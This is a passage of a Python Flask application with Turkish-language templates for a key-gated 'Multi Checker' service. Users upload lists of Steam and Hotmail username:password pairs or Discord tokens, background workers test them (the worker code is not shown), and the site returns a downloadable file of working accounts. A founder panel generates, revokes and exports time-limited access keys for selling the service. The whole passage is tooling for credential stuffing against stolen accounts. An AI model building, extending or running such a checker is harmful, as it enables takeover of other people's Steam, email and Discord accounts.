    <div class="nf-spinner-sub">Hesaplar tek tek deneniyor, lütfen bekle...</div>
</div>
</body></html>"""

RESULT_DONE = """<!DOCTYPE html>
<html lang="tr"><head>""" + HEAD + """</head>
<body>
""" + INTRO + """
<div class="nf-result-page">
    <div class="nf-result-card">
        <div class="nf-result-icon">✓</div>
        <h1 class="nf-result-title">Kontrol Tamamlandı</h1>
        <p class="nf-result-sub">// sonuç dosyası hazır</p>
        <div class="nf-stats">
            <div class="nf-stat">
                <div class="nf-stat-label">TOPLAM</div>
                <div class="nf-stat-value" data-count="{{ total }}">0</div>
            </div>
            <div class="nf-stat">
                <div class="nf-stat-label">ÇALIŞAN</div>
                <div class="nf-stat-value green" data-count="{{ working }}">0</div>
            </div>
        </div>
        <a href="/download/{{ task_id }}" class="btn-nf-download">⬇ SONUCU İNDİR</a>
        <a href="/dashboard/{{ module }}" class="nf-result-back">← Yeni kontrol başlat</a>
    </div>
</div>
<script>
document.querySelectorAll('[data-count]').forEach(el => {
    const target = parseInt(el.dataset.count);
    let current = 0;
    const step = target / 40;
    const timer = setInterval(() => {
        current += step;
        if (current >= target) { current = target; clearInterval(timer); }
        el.textContent = Math.floor(current);
    }, 20);
});
const colors = ['#66c0f4', '#1a9fff', '#fff', '#46d369'];
const container = document.createElement('div');
container.className = 'confetti';
document.body.appendChild(container);
for (let i = 0; i < 60; i++) {
    const p = document.createElement('div');
    p.className = 'confetti-piece';
    p.style.left = Math.random() * 100 + '%';
    p.style.background = colors[Math.floor(Math.random() * colors.length)];
    p.style.animationDuration = (2 + Math.random() * 2) + 's';
    p.style.animationDelay = (Math.random() * 0.5) + 's';
    if (Math.random() > 0.5) p.style.borderRadius = '50%';
    container.appendChild(p);
}
setTimeout(() => container.remove(), 5000);
</script>
</body></html>"""

# ==================== FOUNDER ====================
FOUNDER_LOGIN = """<!DOCTYPE html>
<html lang="tr"><head>""" + HEAD + """</head>
<body>
""" + INTRO + """
<div class="nf-founder-page">
    <div class="nf-founder-card" style="max-width: 480px;">
        <h1 class="nf-founder-title" style="font-size: 38px;">Kurucu Girişi</h1>
        <p class="nf-founder-sub">// key üretmek için yetki ver</p>
        {% with msgs = get_flashed_messages(with_categories=true) %}
          {% for cat, m in msgs %}<div class="nf-flash {{ cat }}">{{ m }}</div>{% endfor %}
        {% endwith %}
        <form method="POST" action="/founder/login">
            <div class="nf-field">
                <label class="nf-field-label">Kurucu Parolası</label>
                <input type="password" name="password" placeholder="••••••••" required autofocus>
            </div>
            <button type="submit" class="btn-nf-login">GİRİŞ YAP</button>
        </form>
        <a href="/" class="nf-found-r">← Ana sayfa</a>
    </div>
</div>
</body></html>"""

FOUNDER_PANEL = """<!DOCTYPE html>
<html lang="tr"><head>""" + HEAD + """</head>
<body>
""" + INTRO + """
<div class="nf-founder-page">
    <div class="nf-founder-card">
        <h1 class="nf-founder-title">Kurucu Paneli</h1>
        <p class="nf-founder-sub">// key üret, yönet ve sil</p>
        {% with msgs = get_flashed_messages(with_categories=true) %}
          {% for cat, m in msgs %}<div class="nf-flash {{ cat }}">{{ m }}</div>{% endfor %}
        {% endwith %}

        <div class="nf-stats-row">
            <div class="nf-mini-stat">
                <div class="nf-mini-stat-value">{{ stats.total }}</div>
                <div class="nf-mini-stat-label">Toplam</div>
            </div>
            <div class="nf-mini-stat active">
                <div class="nf-mini-stat-value">{{ stats.active }}</div>
                <div class="nf-mini-stat-label">Aktif</div>
            </div>
            <div class="nf-mini-stat expired">
                <div class="nf-mini-stat-value">{{ stats.expired }}</div>
                <div class="nf-mini-stat-label">Süresi Doldu</div>
            </div>
            <div class="nf-mini-stat revoked">
                <div class="nf-mini-stat-value">{{ stats.revoked }}</div>
                <div class="nf-mini-stat-label">İptal</div>
            </div>
        </div>

        <form method="POST" action="/founder/generate">
            <div class="nf-field">
                <label class="nf-field-label">Key Süresi</label>
                <select name="duration" class="nf-search" style="padding: 14px 20px; appearance: none; cursor: pointer;">
                    <option value="1h">1 Saat</option>
                    <option value="6h">6 Saat</option>
                    <option value="12h">12 Saat</option>
                    <option value="1d" selected>1 Gün</option>
                    <option value="3d">3 Gün</option>
                    <option value="7d">7 Gün</option>
                    <option value="30d">30 Gün</option>
                    <option value="inf">♾️ Sınırsız</option>
                </select>
            </div>
            <button type="submit" class="btn-red">KEY ÜRET</button>
        </form>

        {% if new_key %}
        <div class="nf-key-display">
            <div class="k-label">✨ YENİ KEY OLUŞTURULDU</div>
            <div class="k-value">{{ new_key }}</div>
            <div class="k-meta">{{ new_key_label }}</div>
        </div>
        {% endif %}

        <div style="font-size:10px;font-weight:700;color:var(--st-blue);text-transform:uppercase;letter-spacing:0.15em;margin:32px 0 14px;font-family:'JetBrains Mono',monospace;">
            ◆ TÜM KEYLER ({{ stats.total }})
        </div>

        {% if keys %}
        <div class="nf-search-wrap">
            <input type="text" class="nf-search" id="keySearch" placeholder="🔍 Key ara...">
        </div>

        <div class="nf-bulk-actions">
            <form method="POST" action="/founder/delete-expired" style="display:inline;" onsubmit="return confirm('Süresi dolmuş tüm keyler silinsin mi?')">
                <button type="submit" class="nf-bulk-btn">🗑 SÜRESİ DOLANLAR</button>
            </form>
            <form method="POST" action="/founder/delete-revoked" style="display:inline;" onsubmit="return confirm('İptal edilmiş tüm keyler silinsin mi?')">
                <button type="submit" class="nf-bulk-btn">🗑 İPTALLER</button>
            </form>
            <a href="/founder/export" class="nf-bulk-btn">⬇ DIŞA AKTAR</a>
            <form method="POST" action="/founder/delete-all" style="display:inline;" onsubmit="return confirm('TÜM keyler silinsin mi? Bu işlem geri alınamaz!')">
                <button type="submit" class="nf-bulk-btn danger">🗑 TÜMÜNÜ SİL</button>
            </form>
        </div>

        {% for k, v in keys|dictsort|reverse %}
            {% set exp = v.expires %}
            {% set is_inf = exp is none %}
            {% set is_exp = exp is not none and exp < now %}
            <div class="nf-key-item {% if v.revoked %}revoked{% endif %}" data-key="{{ k }}">
                <div class="ki-info">
                    <div class="ki-code">{{ k }}</div>
                    <div class="ki-meta">{{ v.label }} · {{ 'süresiz' if is_inf else exp[:16]|replace('T',' ') }}</div>
                </div>
                {% if v.revoked %}<span class="nf-badge revoked">İptal</span>
                {% elif is_exp %}<span class="nf-badge expired">Süresi Doldu</span>
                {% elif is_inf %}<span class="nf-badge inf">♾️</span>
                {% else %}<span class="nf-badge active">Aktif</span>{% endif %}

                <div class="nf-key-actions">
                    <button type="button" class="nf-icon-btn" onclick="copyKey('{{ k }}')" title="Kopyala">📋</button>
                    {% if not v.revoked %}
                    <form method="POST" action="/founder/revoke/{{ k }}" style="display:inline;" onsubmit="return confirm('{{ k }} iptal edilsin mi?')">
                        <button type="submit" class="nf-icon-btn warn" title="İptal Et">⊘</button>
                    </form>
                    {% endif %}
                    <form method="POST" action="/founder/delete/{{ k }}" style="display:inline;" onsubmit="return confirm('{{ k }} silinsin mi?')">
                        <button type="submit" class="nf-icon-btn danger" title="Sil">🗑</button>
                    </form>
                </div>
            </div>
        {% endfor %}
        {% else %}
            <div style="text-align:center;padding:32px;color:var(--text-muted);font-size:13px;font-family:'JetBrains Mono',monospace;">// Henüz key yok</div>
        {% endif %}

        <div style="display:flex;gap:10px;margin-top:28px;">
            <a href="/" style="flex:1;text-align:center;padding:13px;border-radius:3px;background:rgba(102,192,244,0.05);color:var(--st-blue);border:1px solid var(--border-strong);font-size:11px;font-weight:700;text-transform:uppercase;letter-spacing:0.1em;font-family:'JetBrains Mono',monospace;">← Site</a>
            <a href="/founder/logout" style="flex:1;text-align:center;padding:13px;border-radius:3px;background:rgba(229,9,20,0.1);color:#ff6b6b;border:1px solid rgba(229,9,20,0.3);font-size:11px;font-weight:700;text-transform:uppercase;letter-spacing:0.1em;font-family:'JetBrains Mono',monospace;">ÇIKIŞ</a>
        </div>
    </div>
</div>
<script>
function copyKey(k) {
    if (navigator.clipboard) {
        navigator.clipboard.writeText(k).then(() => showToast('✓ KOPYALANDI: ' + k));
    } else {
        const ta = document.createElement('textarea');
        ta.value = k; document.body.appendChild(ta); ta.select();
        document.execCommand('copy'); ta.remove();
        showToast('✓ KOPYALANDI: ' + k);
    }
}
function showToast(msg) {
    let t = document.getElementById('nfToast');
    if (!t) {
        t = document.createElement('div');
        t.id = 'nfToast'; t.className = 'nf-toast';
        document.body.appendChild(t);
    }
    t.textContent = msg;
    t.classList.add('show');
    clearTimeout(t._timer);
    t._timer = setTimeout(() => t.classList.remove('show'), 2200);
}
const searchInput = document.getElementById('keySearch');
if (searchInput) {
    searchInput.addEventListener('input', function(e) {
        const q = e.target.value.toLowerCase().trim();
        document.querySelectorAll('.nf-key-item').forEach(el => {
            const key = (el.dataset.key || '').toLowerCase();
            el.style.display = key.includes(q) ? '' : 'none';
        });
    });
}
</script>
</body></html>"""

# ==================== RENDER ====================
def render_dashboard(active, title, content):
    key = session["key"]
    time_left, pct = get_key_info(key)
    return render_template_string(DASHBOARD_LAYOUT,
        active=active, title=title,
        key_initial=key[:2], avatar_color=avatar_color(key),
        time_left=time_left, content=content)

def render_checker(active, name, desc, action, file_label, format_hint):
    content = render_template_string(CHECKER_TEMPLATE,
        name=name, desc=desc, action=action,
        file_label=file_label, format_hint=format_hint)
    return render_dashboard(active, name, content)

# ==================== ROUTES ====================
@app.route("/")
def index():
    if session.get("key") and validate_key(session["key"])[0]:
        return redirect(url_for("dashboard"))
    q, a = gen_captcha()
    session["captcha_answer"] = a
    return render_template_string(LOGIN_HTML, title="Giriş", captcha_q=q)

@app.route("/login", methods=["POST"])
def login():
    captcha = request.form.get("captcha", "").strip()
    expected = session.pop("captcha_answer", None)
    if not expected or captcha != expected:
        flash("Robot doğrulaması başarısız.", "error")
        return redirect(url_for("index"))
    key = request.form.get("api_key", "").strip().upper()
    valid, info = validate_key(key)
    if not valid:
        flash(info, "error")
        return redirect(url_for("index"))
    session.permanent = True
    session["key"] = key
    return redirect(url_for("dashboard"))

@app.route("/logout")
def logout():
    session.clear()
    return redirect(url_for("index"))

@app.route("/dashboard")
@login_required
def dashboard():
    return render_dashboard("home", "Ana Sayfa", DASHBOARD_HOME)

@app.route("/dashboard/steam")
@login_required
def dashboard_steam():
    return render_checker("steam", "Steam Checker",
        "Steam hesap dosyanı yükle, çalışan hesapları saniyeler içinde ayrıştır.",
        "/dashboard/steam/check", "Steam Hesap Dosyası (.txt)",
        "// her satırda kullaniciadi:sifre")

@app.route("/dashboard/steam/check", methods=["POST"])
@login_required
def steam_check():
    file = request.files.get("file")
    if not file or not file.filename.endswith(".txt"):
        flash("Lütfen .txt dosyası seç.", "error")
        return redirect(url_for("dashboard_steam"))
    task_id = uuid.uuid4().hex
    path = os.path.join(UPLOAD_FOLDER, f"{task_id}_{secure_filename(file.filename)}")
    file.save(path)
    import threading
    threading.Thread(target=process_steam, args=(task_id, path), daemon=True).start()
    return redirect(url_for("result", task_id=task_id, module="steam"))

@app.route("/dashboard/hotmail")
@login_required
def dashboard_hotmail():
    return render_checker("hotmail", "Hotmail Checker",
        "Outlook ve Hotmail hesaplarını IMAP üzerinden doğrula.",
        "/dashboard/hotmail/check", "Hotmail Hesap Dosyası (.txt)",
        "// her satırda email:sifre")

@app.route("/dashboard/hotmail/check", methods=["POST"])
@login_required
def hotmail_check():
    file = request.files.get("file")
    if not file or not file.filename.endswith(".txt"):
        flash("Lütfen .txt dosyası seç.", "error")
        return redirect(url_for("dashboard_hotmail"))
    task_id = uuid.uuid4().hex
    path = os.path.join(UPLOAD_FOLDER, f"{task_id}_{secure_filename(file.filename)}")
    file.save(path)
    import threading
    threading.Thread(target=process_hotmail, args=(task_id, path), daemon=True).start()
    return redirect(url_for("result", task_id=task_id, module="hotmail"))

@app.route("/dashboard/discord")
@login_required
def dashboard_discord():
    return render_checker("discord", "Discord Checker",
        "Discord token listesini doğrula, kullanıcı bilgilerini anında al.",
        "/dashboard/discord/check", "Discord Token Dosyası (.txt)",
        "// her satırda bir token")

@app.route("/dashboard/discord/check", methods=["POST"])
@login_required
def discord_check():
    file = request.files.get("file")
    if not file or not file.filename.endswith(".txt"):
        flash("Lütfen .txt dosyası seç.", "error")
        return redirect(url_for("dashboard_discord"))
    task_id = uuid.uuid4().hex
    path = os.path.join(UPLOAD_FOLDER, f"{task_id}_{secure_filename(file.filename)}")
    file.save(path)
    import threading
    threading.Thread(target=process_discord, args=(task_id, path), daemon=True).start()
    return redirect(url_for("result", task_id=task_id, module="discord"))

@app.route("/dashboard/roblox")
@login_required
def dashboard_roblox():
    return render_dashboard("roblox", "Roblox Checker", MAINTENANCE_CONTENT)

@app.route("/result/<task_id>")
@login_required
def result(task_id):
    if not TASK_ID_RE.match(task_id):
        flash("Geçersiz görev.", "error")
        return redirect(url_for("dashboard"))
    module = request.args.get("module", "steam")
    done = os.path.join(RESULT_FOLDER, f"{task_id}.done")
    if not os.path.exists(done):
        return render_template_string(RESULT_PENDING, title="İşleniyor")
    with open(done) as f:
        total = int(f.read())
    with open(os.path.join(RESULT_FOLDER, f"{task_id}.txt"), "r") as f:
        working = len([l for l in f.readlines() if l.strip()])
    return render_template_string(RESULT_DONE, title="Sonuç",
        total=total, working=working, task_id=task_id, module=module)

@app.route("/download/<task_id>")
@login_required
def download(task_id):
    if not TASK_ID_RE.match(task_id):
        flash("Geçersiz görev.", "error")
        return redirect(url_for("dashboard"))
    p = os.path.join(RESULT_FOLDER, f"{task_id}.txt")
    if not os.path.exists(p):
        flash("Sonuç bulunamadı.", "error")
        return redirect(url_for("dashboard"))
    return send_file(p, as_attachment=True, download_name="calisan_hesaplar.txt")

# ---------- FOUNDER ----------
@app.route("/founder")
def founder_login():
    if session.get("founder"):
        return redirect(url_for("founder_panel"))
    return render_template_string(FOUNDER_LOGIN, title="Kurucu Girişi")

@app.route("/founder/login", methods=["POST"])
def founder_login_post():
    if request.form.get("password") == FOUNDER_PASSWORD:
        session["founder"] = True
        return redirect(url_for("founder_panel"))
    flash("Parola yanlış.", "error")
    return redirect(url_for("founder_login"))

@app.route("/founder/panel")
@founder_required
def founder_panel():
    keys = load_keys()
    now = datetime.now()
    stats = compute_key_stats(keys, now)
    return render_template_string(FOUNDER_PANEL, title="Kurucu Paneli",
        keys=keys, now=now.isoformat(), stats=stats,
        new_key=None, new_key_label=None)

@app.route("/founder/generate", methods=["POST"])
@founder_required
def founder_generate():
    duration = request.form.get("duration", "1d")
    if duration not in KEY_DURATIONS:
        flash("Geçersiz süre.", "error")
        return redirect(url_for("founder_panel"))
    key, label = generate_key(duration)
    keys = load_keys()
    now = datetime.now()
    stats = compute_key_stats(keys, now)
    return render_template_string(FOUNDER_PANEL, title="Kurucu Paneli",
        keys=keys, now=now.isoformat(), stats=stats,
        new_key=key, new_key_label=label)

@app.route("/founder/delete/<key>", methods=["POST"])
@founder_required
def founder_delete(key):
    if delete_key(key):
        flash(f"Key silindi: {key}", "info")
    else:
        flash("Key bulunamadı.", "error")
    return redirect(url_for("founder_panel"))

@app.route("/founder/revoke/<key>", methods=["POST"])
@founder_required
def founder_revoke(key):
    if revoke_key(key):
        flash(f"Key iptal edildi: {key}", "info")
    else:
        flash("Key bulunamadı.", "error")
    return redirect(url_for("founder_panel"))

@app.route("/founder/delete-expired", methods=["POST"])
@founder_required
def founder_delete_expired():
    now = datetime.now()
    count = bulk_delete(lambda k, v: (
        not v.get("revoked") and v.get("expires") is not None
        and datetime.fromisoformat(v["expires"]) < now
    ))
    flash(f"{count} süresi dolmuş key silindi.", "info")
    return redirect(url_for("founder_panel"))

@app.route("/founder/delete-revoked", methods=["POST"])
@founder_required
def founder_delete_revoked():
    count = bulk_delete(lambda k, v: v.get("revoked", False))
    flash(f"{count} iptal edilmiş key silindi.", "info")
    return redirect(url_for("founder_panel"))

@app.route("/founder/delete-all", methods=["POST"])
@founder_required
def founder_delete_all():
    keys = load_keys()
    count = len(keys)
    save_keys({})
    flash(f"Tüm keyler silindi ({count} adet).", "info")
    return redirect(url_for("founder_panel"))

@app.route("/founder/export")
@founder_required
def founder_export():
    import io
    keys = load_keys()
    buf = json.dumps(keys, indent=2, ensure_ascii=False).encode("utf-8")
    return send_file(
        io.BytesIO(buf),
        mimetype="application/json",
        as_attachment=True,
        download_name="keys_export.json",
    )

@app.route("/founder/logout")
def founder_logout():
    session.pop("founder", None)
    return redirect(url_for("index"))

# ==================== MAIN ====================
if __name__ == "__main__":
    print("\n" + "="*50)
    print("  MULTI CHECKER BAŞLATILDI")
    print("  http://localhost:5000")
    print("  Kurucu: /founder")
    print("="*50 + "\n")
    app.run(host="0.0.0.0", port=5000, debug=False, threaded=True)